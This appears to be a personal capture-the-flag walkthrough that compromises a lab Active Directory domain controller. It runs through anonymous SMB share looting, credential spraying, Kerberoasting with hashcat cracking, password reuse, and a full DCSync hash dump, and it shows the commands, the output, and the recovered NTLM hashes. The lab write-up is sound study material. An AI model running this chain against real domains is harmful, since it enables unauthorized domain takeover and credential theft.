Rustscan 10.1.20.46



Open ports:

| Port        | Service          |
| ----------- | ---------------- |
| 53          | DNS              |
| 88          | Kerberos         |
| 135         | MSRPC            |
| 139         | SMB              |
| 389         | LDAP             |
| 445         | SMB              |
| 464         | kpasswd5         |
| 593         | http-rpc-epmap   |
| 636         | ldapssl          |
| 3268        | globalcatLDAP    |
| 3269        | globalcatLDAPssl |
| 3389        | ms-wbt-server    |
| 5985        | wsman            |
| 9389        | adws             |
| 49664-49708 | rpc              |

Connect smbclient anonymously to view shares. We go into non-default share notes and obtain 
`mprice:*martini*`. Save it in creds.txt.
```
┌──(kali㉿kali)-[~/ADchain/MaritiniAD]
└─$ smbclient -L //10.1.20.46/ -N                       
        Sharename       Type      Comment
        ---------       ----      -------
        ADMIN$          Disk      Remote Admin
        C$              Disk      Default share
        IPC$            IPC       Remote IPC
        NETLOGON        Disk      Logon server share 
        notes           Disk      
        SYSVOL          Disk      Logon server share 


┌──(kali㉿kali)-[~/ADchain/MaritiniAD]
└─$ smbclient //10.1.20.46/notes -N
Try "help" to get a list of possible commands.
smb: \> ls
  .                                   D        0  Sat Jan 17 11:38:39 2026
  ..                                DHS        0  Sat Jan 17 11:38:33 2026
  notes.txt                           A      129  Sat Jan 17 11:38:47 2026
m
                7731967 blocks of size 4096. 1618058 blocks available
smb: \> mget notes.txt
Get file notes.txt? yes
getting file \notes.txt of size 129 as notes.txt (0.1 KiloBytes/sec) (average 0.1 KiloBytes/sec)

┌──(kali㉿kali)-[~/ADchain/MaritiniAD]
└─$ cat notes.txt 
- Order more gin for lakeside
- Look for an engagement ring
- Check that notes works from Linux Mint

creds
mprice:*martini*         
```

Credspray `mprice:*martini*`
```
========== Testing protocol: smb ==========

[*] Testing: smb | Auth: Domain
[CMD] nxc smb 10.1.20.46 -u /tmp/tmp.QtpPE1HWEN -p /tmp/tmp.tu8lfx7OVA  --continue-on-success
━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
SMB         10.1.20.46      445    DC01             [*] Windows 11 / Server 2025 Build 26100 x64 (name:DC01) (domain:DRY.MARTINI.BARS) (signing:False) (SMBv1:False) (Null Auth:True) (DC:True)                                                                                                                         
SMB         10.1.20.46      445    DC01             [+] DRY.MARTINI.BARS\mprice:*martini* 
━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━


[*] Testing: smb | Auth: Local
[CMD] nxc smb 10.1.20.46 -u /tmp/tmp.QtpPE1HWEN -p /tmp/tmp.tu8lfx7OVA --local-auth --continue-on-success
━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
SMB         10.1.20.46      445    DC01             [*] Windows 11 / Server 2025 Build 26100 x64 (name:DC01) (domain:DC01) (signing:False) (SMBv1:False) (Null Auth:True) (DC:True)                                                                                                                                     
SMB         10.1.20.46      445    DC01             [-] DC01\mprice:*martini* STATUS_LOGON_FAILURE 
━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━

========== Testing protocol: rdp ==========

[*] Testing: rdp | Auth: Domain
[CMD] nxc rdp 10.1.20.46 -u /tmp/tmp.vMngkiwnq3 -p /tmp/tmp.Q7FXPWdlce  --continue-on-success
━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
RDP         10.1.20.46      3389   DC01             [*] Windows 11 / Server 2025 Build 26100 (name:DC01) (domain:DRY.MARTINI.BARS) (nla:True)
RDP         10.1.20.46      3389   DC01             [+] DRY.MARTINI.BARS\mprice:*martini*
━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━


[*] Testing: rdp | Auth: Local
[CMD] nxc rdp 10.1.20.46 -u /tmp/tmp.vMngkiwnq3 -p /tmp/tmp.Q7FXPWdlce --local-auth --continue-on-success
━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
RDP         10.1.20.46      3389   DC01             [*] Windows 11 / Server 2025 Build 26100 (name:DC01) (domain:DC01) (nla:True)
RDP         10.1.20.46      3389   DC01             [-] DC01\mprice:*martini* (STATUS_LOGON_FAILURE)
━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━

========== Testing protocol: winrm ==========

[*] Testing: winrm | Auth: Domain
[CMD] nxc winrm 10.1.20.46 -u /tmp/tmp.8x4ntmV7Zn -p /tmp/tmp.wGNuOH9WVY  --continue-on-success
━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
WINRM       10.1.20.46      5985   DC01             [*] Windows 11 / Server 2025 Build 26100 (name:DC01) (domain:DRY.MARTINI.BARS) 
WINRM       10.1.20.46      5985   DC01             [-] DRY.MARTINI.BARS\mprice:*martini*
━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━


[*] Testing: winrm | Auth: Local
[CMD] nxc winrm 10.1.20.46 -u /tmp/tmp.8x4ntmV7Zn -p /tmp/tmp.wGNuOH9WVY --local-auth --continue-on-success
━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
WINRM       10.1.20.46      5985   DC01             [*] Windows 11 / Server 2025 Build 26100 (name:DC01) (domain:DRY.MARTINI.BARS) 
WINRM       10.1.20.46      5985   DC01             [-] DC01\mprice:*martini*
━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━

```

Try Kerberoasting and As-reproasting. Nothing
```
┌──(kali㉿kali)-[~/ADchain/MaritiniAD]
└─$ netexec ldap 10.1.20.46 -u mprice  -p '*martini*' --asreproast asrep.txt 
LDAP        10.1.20.46      389    DC01             [*] Windows 11 / Server 2025 Build 26100 (name:DC01) (domain:DRY.MARTINI.BARS) (signing:Enforced) (channel binding:No TLS cert)                                                                                                                                     
LDAP        10.1.20.46      389    DC01             [+] DRY.MARTINI.BARS\mprice:*martini* 
LDAP        10.1.20.46      389    DC01             No entries found!

┌──(kali㉿kali)-[~/ADchain/MaritiniAD]
└─$ netexec ldap 10.1.20.46 -u mprice  -p '*martini*' --kerberoasting kerberoast.txt                       
LDAP        10.1.20.46      389    DC01             [*] Windows 11 / Server 2025 Build 26100 (name:DC01) (domain:DRY.MARTINI.BARS) (signing:Enforced) (channel binding:No TLS cert)                                                                                                                                     
LDAP        10.1.20.46      389    DC01             [+] DRY.MARTINI.BARS\mprice:*martini* 
LDAP        10.1.20.46      389    DC01             [*] Skipping disabled account: krbtgt
LDAP        10.1.20.46      389    DC01             [*] Total of records returned 1
LDAP        10.1.20.46      389    DC01             [-] Some other OSError occurred: [Errno Connection error (DRY.MARTINI.BARS:88)] [Errno -2] Name or service not known
LDAP        10.1.20.46      389    DC01             [-] Error retrieving TGT for DRY.MARTINI.BARS\mprice from None
```

Try to collect bloodhound so see what we can possibly compromised.
```
┌──(kali㉿kali)-[~/ADchain/MaritiniAD]
└─$ netexec ldap dc01.dry.martini.bars -u mprice -p '*martini*' -k --bloodhound -c All --dns-server 10.1.20.46
LDAP        dc01.dry.martini.bars 389    DC01             [*] Windows 11 / Server 2025 Build 26100 (name:DC01) (domain:DRY.MARTINI.BARS) (signing:Enforced) (channel binding:No TLS cert) 
LDAP        dc01.dry.martini.bars 389    DC01             [+] DRY.MARTINI.BARS\mprice:*martini* 
LDAP        dc01.dry.martini.bars 389    DC01             Resolved collection methods: acl, adcs, container, dcom, group, localadmin, loggedon, objectprops, psremote, rdp, session, trusts                                                                                                                             
LDAP        dc01.dry.martini.bars 389    DC01             Excluded collection methods: 
LDAP        dc01.dry.martini.bars 389    DC01             Using kerberos auth without ccache, getting TGT
LDAP        dc01.dry.martini.bars 389    DC01             [-] BloodHound collection failed: LDAPSocketOpenError - invalid server address
```

Gave up. Cheated. Apparently the kerberos command is supposed to pass.
```
┌──(kali㉿kali)-[~/ADchain/MaritiniAD]
└─$ netexec ldap 10.1.20.46 -u mprice  -p '*martini*' --kerberoasting kerberoast.txt         
LDAP        10.1.20.46      389    DC01             [*] Windows 11 / Server 2025 Build 26100 (name:DC01) (domain:DRY.MARTINI.BARS) (signing:Enforced) (channel binding:No TLS cert) 
LDAP        10.1.20.46      389    DC01             [+] DRY.MARTINI.BARS\mprice:*martini* 
LDAP        10.1.20.46      389    DC01             [*] Skipping disabled account: krbtgt
LDAP        10.1.20.46      389    DC01             [*] Total of records returned 1
LDAP        10.1.20.46      389    DC01             [*] sAMAccountName: ATHENA_SVC, memberOf: ['CN=Remote Management Users,CN=Builtin,DC=DRY,DC=MARTINI,DC=BARS', 'CN=Remote Desktop Users,CN=Builtin,DC=DRY,DC=MARTINI,DC=BARS'], pwdLastSet: 2026-01-20 13:20:32.856622, lastLogon: <never>
LDAP        10.1.20.46      389    DC01             $krb5tgs$23$*ATHENA_SVC$DRY.MARTINI.BARS$DRY.MARTINI.BARS\ATHENA_SVC*$48fe2b31221956889d401ec740d44da7$f511d6a3b9cb7dc5146e443621419886a6cceb150c5bddbc5174828e4fa59b296e6978a58f29fcdb9df19647452e7f8347531e719cc2567be20ff26e1f4ea2c0a7dc22934d88c85f1c12dd74e7f60cf568a1d1cbaf839a67904dbde7a9854798e099e8c75eb1a5510181eaade4e396ab0c9d3fdea277564dc8cd6ef40cc0537a602e2bdcd4c9cb20f47eff8f855fc644a0cebdf576433920e320255fe1cfeddaef6c80163e7b275e1787f9b0d03da3fe6621816da81a1f52a69e68c482da37328c3e6b770fdf82b3d78963d675bdcd7a6fed828d5aef21974cf75f66d845f3a0d06cb3f6fece8a8f7ea42b4d585bca24912dff511b861cd58586ec29bcec533afff9c9cadd1006bdad80da5ed7e41e4199cea1fe8d6a68745136c9f8017c5c99ae302c4cf8666f96459bf3cda5aeb8fc281b8054f5d99cd20db0099d6e5e5c37a3243477179095ccefe65b87a7dd6871d6c1d0cca92e28e3d89a3946f9d3528b2e5b4f873a2e746e06b7ad964cdd837653654f1ed016d6a5a2d7a97b736d5ba7589856f77b4d415718c1e78f2f51b8433b3854a156f262de34f9fd020fe1b0b5a672beae20bb4308ea841f8497eefd3cba01060a3a29b8fcf7aa5e162ac044d7e01210698bd897f1421d89d933996ccff72a8c059997815351d8729b283f0d4ab12ed4836356ea0f336171a8e48f9668dcadacac67d385c6ae3fd4ab8c77aa5e75dcca1a66b6f35acee7bf7e5a717f1c113b9826a4c50aea16b11086d99598ef08b635f4cf48b5fb3f2fda4d386698e0de8a38872153161576d9e362fa6f979aaa9f456574268e89c57766a6f7b6e6fe22b875d9cbbceab6fbe7d091f39a70d544d8548a7f3963b936b98fe45927b95e37276ff05d740d2fbe84dde55aa24a6536f047a605d63457b013533e8d95e8a7608d0bbf521fce61ea44173d04a6efc0ffd2ea5996a3c3ffeaaa3c08a69c31e9478badbbc3d337fc5f2e8d0dd6cdf7d7c9f83a1e9c04a1ea10d4ca2f4847d36fc7c1fb0ba558406f915b4493035f59af796d1b77885665a42c64a96d3521913fd05e783ca18b950584424a3b705fa3dd0c8584bc0a474e2a69a6102c057fbb099cdb9614402ab17982b0ffe980fd6aaaf75803da553b890cb60d400b2645c5417a039950cde8ab0422f63b50712515387305baa2ff8d26decd242a1f56cec5840f689e3d1091c89698f1fe30c5cd4a35c643b35cc28e76c9b69680554de01df15bb87549de86ff1f8d245a2d24fe131b0f4a7b4052a3176774d9069348a2a21d2c318c01b40719fa8fd17a8c0be6aae7d3b2c969640054df2e6c82220e60c482e5a9487c199cabd8468261fdb26a251df93f620c60c6d653b533e14e0bc6b242237a400f9e0dbd4948cb9bf49b0fb68e16c92993a238f5ed98f1994afe057371644dbc8b0f3957c46a9be5dcfd5ac1689da659bb0a7693688a0cf9fa6e1af7962eaf34e64bbe47b756b5493113eaa17029a76bb41037c098b12e76cb44ef0c

```

A couple of things also helped line up this run:

- The **CE tool** (vs the legacy collector that was never going to produce CE-compatible output anyway).
- The **`/etc/hosts` FQDN entry** — Kerberos tickets are bound to names, so `dc01.dry.martini.bars` resolving correctly matters; an IP would've broken the ticket.
- The `ntpdate` sync — probably not decisive (your TGT was being issued fine before, which means skew was already within tolerance), but it removes time as a variable
	```
	sudo ntpdate 10.1.20.46 2>/dev/null || sudo rdate -n 10.1.20.46
	```


```
┌──(kali㉿kali)-[~/ADchain/MaritiniAD]
└─$ hashcat -m 13100 athena.hash /usr/share/wordlists/rockyou.txt
hashcat (v8.0.0) starting

OpenCL API (OpenCL 3.0 PoCL 7.1+debian  Linux, None+Asserts, RELOC, SPIR-V, LLVM 21.1.8, SLEEF, DISTRO, POCL_DEBUG) - Platform #1 [The pocl project]
===================================================================================

$krb5tgs$23$*ATHENA_SVC$DRY.MARTINI.BARS$DRY.MARTINI.BARS\ATHENA_SVC*$48fe2b31221956889d401ec740d44da7$f511d6a3b9cb7dc5146e443621419886a6cceb150c5bddbc5174828e4fa59b296e6978a58f29fcdb9df19647452e7f8347531e719cc2567be20ff26e1f4ea2c0a7dc22934d88c85f1c12dd74e7f60cf568a1d1cbaf839a67904dbde7a9854798e099e8c75eb1a5510181eaade4e396ab0c9d3fdea277564dc8cd6ef40cc0537a602e2bdcd4c9cb20f47eff8f855fc644a0cebdf576433920e320255fe1cfeddaef6c80163e7b275e1787f9b0d03da3fe6621816da81a1f52a69e68c482da37328c3e6b770fdf82b3d78963d675bdcd7a6fed828d5aef21974cf75f66d845f3a0d06cb3f6fece8a8f7ea42b4d585bca24912dff511b861cd58586ec29bcec533afff9c9cadd1006bdad80da5ed7e41e4199cea1fe8d6a68745136c9f8017c5c99ae302c4cf8666f96459bf3cda5aeb8fc281b8054f5d99cd20db0099d6e5e5c37a3243477179095ccefe65b87a7dd6871d6c1d0cca92e28e3d89a3946f9d3528b2e5b4f873a2e746e06b7ad964cdd837653654f1ed016d6a5a2d7a97b736d5ba7589856f77b4d415718c1e78f2f51b8433b3854a156f262de34f9fd020fe1b0b5a672beae20bb4308ea841f8497eefd3cba01060a3a29b8fcf7aa5e162ac044d7e01210698bd897f1421d89d933996ccff72a8c059997815351d8729b283f0d4ab12ed4836356ea0f336171a8e48f9668dcadacac67d385c6ae3fd4ab8c77aa5e75dcca1a66b6f35acee7bf7e5a717f1c113b9826a4c50aea16b11086d99598ef08b635f4cf48b5fb3f2fda4d386698e0de8a38872153161576d9e362fa6f979aaa9f456574268e89c57766a6f7b6e6fe22b875d9cbbceab6fbe7d091f39a70d544d8548a7f3963b936b98fe45927b95e37276ff05d740d2fbe84dde55aa24a6536f047a605d63457b013533e8d95e8a7608d0bbf521fce61ea44173d04a6efc0ffd2ea5996a3c3ffeaaa3c08a69c31e9478badbbc3d337fc5f2e8d0dd6cdf7d7c9f83a1e9c04a1ea10d4ca2f4847d36fc7c1fb0ba558406f915b4493035f59af796d1b77885665a42c64a96d3521913fd05e783ca18b950584424a3b705fa3dd0c8584bc0a474e2a69a6102c057fbb099cdb9614402ab17982b0ffe980fd6aaaf75803da553b890cb60d400b2645c5417a039950cde8ab0422f63b50712515387305baa2ff8d26decd242a1f56cec5840f689e3d1091c89698f1fe30c5cd4a35c643b35cc28e76c9b69680554de01df15bb87549de86ff1f8d245a2d24fe131b0f4a7b4052a3176774d9069348a2a21d2c318c01b40719fa8fd17a8c0be6aae7d3b2c969640054df2e6c82220e60c482e5a9487c199cabd8468261fdb26a251df93f620c60c6d653b533e14e0bc6b242237a400f9e0dbd4948cb9bf49b0fb68e16c92993a238f5ed98f1994afe057371644dbc8b0f3957c46a9be5dcfd5ac1689da659bb0a7693688a0cf9fa6e1af7962eaf34e64bbe47b756b5493113eaa17029a76bb41037c098b12e76cb44ef0c:1dirtymartini
```

We get another credential `athena_svc:1dirtymartin`
Credspray winrm
```
========== Testing protocol: winrm ==========

[*] Testing: winrm | Auth: Domain
[CMD] nxc winrm 10.1.20.46 -u athena_svc -p 1dirtymartini  --continue-on-success
━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
WINRM       10.1.20.46      5985   DC01             [*] Windows 11 / Server 2025 Build 26100 (name:DC01) (domain:DRY.MARTINI.BARS) 
WINRM       10.1.20.46      5985   DC01             [+] DRY.MARTINI.BARS\athena_svc:1dirtymartini (Pwn3d!)
━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━


[*] Testing: winrm | Auth: Local
[CMD] nxc winrm 10.1.20.46 -u athena_svc -p 1dirtymartini --local-auth --continue-on-success
━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
WINRM       10.1.20.46      5985   DC01             [*] Windows 11 / Server 2025 Build 26100 (name:DC01) (domain:DRY.MARTINI.BARS) 
WINRM       10.1.20.46      5985   DC01             [-] DC01\athena_svc:1dirtymartini
━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
```

Enumerate all users. Seems like athena has a t0 account which possibly has admin rights
```
┌──(kali㉿kali)-[~/ADchain/MaritiniAD]
└─$ nxc smb 10.1.20.46 -u 'ATHENA_SVC' -p '1dirtymartini' --users
SMB         10.1.20.46      445    DC01             [*] Windows 11 / Server 2025 Build 26100 x64 (name:DC01) (domain:DRY.MARTINI.BARS) (signing:False) (SMBv1:False) (Null Auth:True) (DC:True)
SMB         10.1.20.46      445    DC01             [+] DRY.MARTINI.BARS\ATHENA_SVC:1dirtymartini 
SMB         10.1.20.46      445    DC01             -Username-                    -Last PW Set-       -BadPW- -Description-                                               
SMB         10.1.20.46      445    DC01             Administrator                 2026-01-12 16:00:19 0       Built-in account for administering the computer/domain 
SMB         10.1.20.46      445    DC01             Guest                         <never>             0       Built-in account for guest access to the computer/domain 
SMB         10.1.20.46      445    DC01             krbtgt                        2026-01-17 01:19:20 0       Key Distribution Center Service Account 
SMB         10.1.20.46      445    DC01             mprice                        2026-01-17 16:40:55 0        
SMB         10.1.20.46      445    DC01             athena.t0                     2026-01-20 18:20:44 0        
SMB         10.1.20.46      445    DC01             ATHENA_SVC                    2026-01-20 18:20:32 0        
SMB         10.1.20.46      445    DC01             [*] Enumerated 6 local users: DRY
```

We got pwned on smb for athena.t0
```
┌──(kali㉿kali)-[~/ADchain/MaritiniAD]
└─$ netexec smb 10.1.20.46 -u users.txt  -p '1dirtymartini'         
SMB         10.1.20.46      445    DC01             [*] Windows 11 / Server 2025 Build 26100 x64 (name:DC01) (domain:DRY.MARTINI.BARS) (signing:False) (SMBv1:False) (Null Auth:True) (DC:True)                                                                                                                         
SMB         10.1.20.46      445    DC01             [-] DRY.MARTINI.BARS\Administrator:1dirtymartini STATUS_LOGON_FAILURE 
SMB         10.1.20.46      445    DC01             [-] DRY.MARTINI.BARS\Guest:1dirtymartini STATUS_LOGON_FAILURE 
SMB         10.1.20.46      445    DC01             [-] DRY.MARTINI.BARS\krbtgt:1dirtymartini STATUS_LOGON_FAILURE 
SMB         10.1.20.46      445    DC01             [-] DRY.MARTINI.BARS\mprice:1dirtymartini STATUS_LOGON_FAILURE 
SMB         10.1.20.46      445    DC01             [+] DRY.MARTINI.BARS\athena.t0:1dirtymartini (Pwn3d!)
```

Run impacket-secretsdump. The original command without -just-dc flag is too slow.
```
┌──(kali㉿kali)-[~/ADchain/MaritiniAD]
└─$ impacket-secretsdump dry.martini.bars/athena.t0:'1dirtymartini'@10.1.20.46 -just-dc
Impacket v0.14.0.dev0 - Copyright Fortra, LLC and its affiliated companies 

[*] Dumping Domain Credentials (domain\uid:rid:lmhash:nthash)
[*] Using the DRSUAPI method to get NTDS.DIT secrets
Administrator:500:aad3b435b51404eeaad3b435b51404ee:d5cad8a9782b2879bf316f56936f1e36:::
Guest:501:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
krbtgt:502:aad3b435b51404eeaad3b435b51404ee:22ebc290e67668629c8d0812662a9c51:::
DRY.MARTINI.BARS\mprice:1104:aad3b435b51404eeaad3b435b51404ee:821e97e217ddc6e433ac92e0b92955fc:::
DRY.MARTINI.BARS\athena.t0:1105:aad3b435b51404eeaad3b435b51404ee:5f4ae3ddff03f730dd0f1ab97f5849eb:::
DRY.MARTINI.BARS\ATHENA_SVC:1106:aad3b435b51404eeaad3b435b51404ee:5f4ae3ddff03f730dd0f1ab97f5849eb:::
DC01$:1000:aad3b435b51404eeaad3b435b51404ee:d466a19e14d2ca324c54d8f5ffdbb70a:::
[*] Kerberos keys grabbed

```
ntlm hash of krbtgt :`22ebc290e67668629c8d0812662a9c51`

Alternative:
`impacket-psexec` would give you a SYSTEM shell and you could run mimikatz
```
lsadump::dcsync
```
